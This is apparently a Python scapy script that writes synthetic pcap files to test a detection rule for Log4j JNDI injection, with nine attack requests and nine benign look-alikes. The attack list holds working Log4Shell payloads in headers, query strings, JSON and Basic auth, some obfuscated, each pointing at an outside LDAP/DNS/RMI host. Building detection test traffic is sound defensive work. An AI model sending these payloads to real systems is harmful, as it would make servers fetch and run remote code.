#!/usr/bin/env python3
"""Crafted (synthetic) traffic for rule 230. Origin: crafted, NOT a lab capture.
Writes out/attack.pcap (variants without an external trace) and out/benign.pcap.
Usage: python3 gen.py  (needs scapy)"""
import base64, os
from scapy.all import Ether, IP, TCP, Raw, wrpcap
C, S = "10.0.0.1", "10.0.0.2"
Ec = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
Es = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")
def flow(sport, payload, dport=80):
    rsp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok"
    return [Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="S", seq=100),
            Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="SA", seq=500, ack=101),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101, ack=501),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="PA", seq=101, ack=501)/Raw(payload),
            Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="PA", seq=501, ack=101+len(payload))/Raw(rsp),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101+len(payload), ack=501+len(rsp))]
def get(path="/", **h):
    hdr = {"Host": "victim.test", "User-Agent": "curl/7.74.0", "Accept": "*/*"}; hdr.update({k.replace("_","-"): v for k, v in h.items()})
    return (f"GET {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdr.items()) + "\r\n").encode()
def post(body, path="/api"):
    return (f"POST {path} HTTP/1.1\r\nHost: victim.test\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\n\r\n{body}").encode()

attacks = [  # (name, payload)
  ("A1 plain ldap in User-Agent",          get(User_Agent="${jndi:ldap://203.0.113.9:1389/a}")),
  ("A2 dns in Referer",                    get(Referer="${jndi:dns://203.0.113.9/a}")),
  ("A3 ldaps in Cookie",                   get(Cookie="session=${jndi:ldaps://203.0.113.9:636/a}")),
  ("A4 env default obfuscation in X-Forwarded-For", get(X_Forwarded_For="${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//203.0.113.9:1389/a}")),
  ("A5 lower/upper obfuscation in header", get(X_Api_Version="${${lower:J}${upper:n}${lower:D}${upper:i}:${lower:l}${lower:d}${lower:a}${lower:p}://203.0.113.9/a}")),
  ("A6 percent-encoded in query string",   get("/?x=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D")),
  ("A7 JSON body (POST)",                  post('{"user":"${jndi:rmi://203.0.113.9:1099/a}"}')),
  ("A8 base64 in Authorization: Basic",    get(Authorization="Basic " + base64.b64encode(b"admin:${jndi:ldap://203.0.113.9/a}").decode())),
  ("A9 uppercase JNDI",                    get(User_Agent="${JNDI:LDAP://203.0.113.9/a}")),
]
benign = [
  ("B1 plain GET",                         get("/index.html")),
  ("B2 template-looking text",             get("/?tpl=${user}&n=${count}")),
  ("B3 shell-style default",               get("/?p=${HOME:-/root}", User_Agent="Mozilla/5.0 (X11; Linux x86_64)")),
  ("B4 word jndi without lookup",          get("/docs/jndi:ldap-howto.html")),
  ("B5 lower lookup, not jndi",            get(Referer="http://x/${lower:ABC}")),
  ("B6 Basic auth with ordinary creds",    get(Authorization="Basic " + base64.b64encode(b"admin:s3cret").decode())),
  ("B7 JSON body with ${var}",             post('{"msg":"hello ${name}, jndi is a Java API"}')),
  ("B8 url-encoded benign",                get("/?q=%24%7Bprice%7D+%3A+100")),
  ("B9 Log4j non-jndi lookup",             get(User_Agent="${java:version}")),
]
def build(items, base):
    pk = []
    for i, (_, pl) in enumerate(items): pk += flow(base + i, pl)
    return pk
os.makedirs("out", exist_ok=True)
wrpcap("out/attack.pcap", build(attacks, 41000))
wrpcap("out/benign.pcap", build(benign, 42000))
for n, _ in attacks + benign: print(n)
